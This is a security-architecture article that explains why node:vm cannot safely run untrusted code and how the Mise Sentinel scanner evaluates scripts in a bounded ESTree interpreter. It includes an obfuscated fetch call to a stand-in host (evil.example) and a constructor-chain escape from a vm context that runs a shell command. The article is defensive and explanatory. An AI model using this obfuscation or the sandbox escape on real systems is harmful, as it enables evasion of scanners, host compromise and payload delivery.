# Building a Zero-Execution JavaScript Sandbox Without node:vm

How string concatenation and dynamic `Function` assembly evade static AST scanners, why Node.js `node:vm` is a broken security boundary, and how Mise Sentinel evaluates untrusted scripts inside a zero-execution ESTree interpreter.

`Security Architecture` · `AST Analysis` · `Worker Threads` · `Mise Sentinel` · `Mise Browser`

---

## 1. The Problem: Static AST Rules Are Blind to Runtime Assembly

Static Abstract Syntax Tree (AST) scanners are fast and deterministic, which makes them ideal for inspecting downloads and clipboard pastes in milliseconds. However, static rules hit an obvious wall as soon as an attacker splits strings at runtime:

```javascript
const verb = ['fe', 'tch'].join('');
const target = ['ht', 'tps://', 'evil.example/payload.sh'].join('');
globalThis[verb](target);
```

A static AST rule looking for a `CallExpression` named `fetch` sees nothing suspicious: just array literals, `.join('')`, and a computed member access on `globalThis`. Yet the moment the script runs, it exfiltrates data or pulls a second-stage dropper.

To unwrap payloads like this in [Mise Sentinel](/guide/sentinel-scanning-and-dissectors), I needed dynamic inspection that could evaluate string assembly and control flow without letting untrusted code touch the host system.

---

## 2. The Attempted Solution: Isolating Code in `node:vm`

The textbook Node.js reflex for running untrusted JavaScript is `node:vm` (`vm.runInNewContext`). You create a blank context object, pass a `timeout`, and let V8 run the snippet.

### The Security Fail: `node:vm` Is Not a Security Boundary

Even the official Node.js documentation warns that `node:vm` is **not** a mechanism for running untrusted code safely. Because V8 objects inside a `vm` context share prototypes and constructors with the host realm, a single line escapes back to the host `process`:

```javascript
const hostProcess = this.constructor.constructor('return process')();
hostProcess.mainModule.require('child_process').execSync('id');
```

Worse, `node:vm` compiles untrusted JavaScript directly inside V8, exposing the browser process to JIT compiler bugs, infinite microtask queues that bypass synchronous timeouts, and prototype pollution across realms. Using `node:vm` inside a browser security suite would turn the scanner itself into a high-severity attack surface.

---

## 3. The Architectural Fix: A Bounded Zero-Execution ESTree Evaluator

Instead of compiling untrusted JavaScript in V8, I built a zero-execution AST interpreter in `main/sentinel/detonation/astEvaluator.js` running inside an ephemeral `worker_threads` worker (`sandboxWorker.js`).

```mermaid
flowchart LR
    Input["Untrusted JS"] --> Parse["acorn ESTree Parse"]
    Parse --> Worker["Disposable worker_threads Worker"]
    Worker --> Eval["Map-Backed AST Interpreter"]
    Eval --> Stubs["Instrumented Stubs (DYN-001 to DYN-004)"]
    Stubs --> Static["Static Scanner & Attack Narrative"]
```

Key isolation boundaries enforced by design (and audited by Mise's Gate G6 regression test):

* **Zero V8 Execution & Zero `node:vm`**: `main/sentinel/` contains zero imports of `node:vm` and never calls V8 `eval` or `Function` on untrusted payloads. `acorn` parses the script into pure JSON-like ESTree nodes, and the evaluator walks those nodes in plain JavaScript.
* **`Map`-Backed Environments**: Variables and scopes live in isolated `Map` instances rather than plain objects, eliminating `__proto__` and `constructor.constructor` prototype-chain escapes.
* **Deterministic Resource Caps**: The interpreter enforces a `50,000`-step execution budget, a `4 MB` synthetic allocation cap, and a `32`-frame call-depth limit, sitting inside strict V8 worker heap limits (`32 MB` max old-generation / `8 MB` young-generation) and a hard `1.5 s` wall-clock `worker.terminate()` kill timer.
* **Zero Host Capabilities**: The sandbox worker exposes no filesystem, `child_process`, network socket, or Electron IPC APIs.
* **Instrumented Security Stubs**: Synthetic globals record runtime `eval`/`Function`/string-timer assembly (`SENTINEL-DYN-001`), attempted `fetch`/`XHR`/`WebSocket`/`sendBeacon` URLs (`SENTINEL-DYN-002`), DOM/script injection and ActiveX calls (`SENTINEL-DYN-003`), and `WebAssembly` instantiation (`SENTINEL-DYN-004`).

Every string and URL recovered during AST evaluation is fed back through Sentinel's static scanners and correlated into the plain-English **Attack Narrative** card. Infinite loops and memory bombs are halted cleanly within deterministic bounds, while obfuscated loaders reveal their decoded URLs without ever executing a single V8 instruction.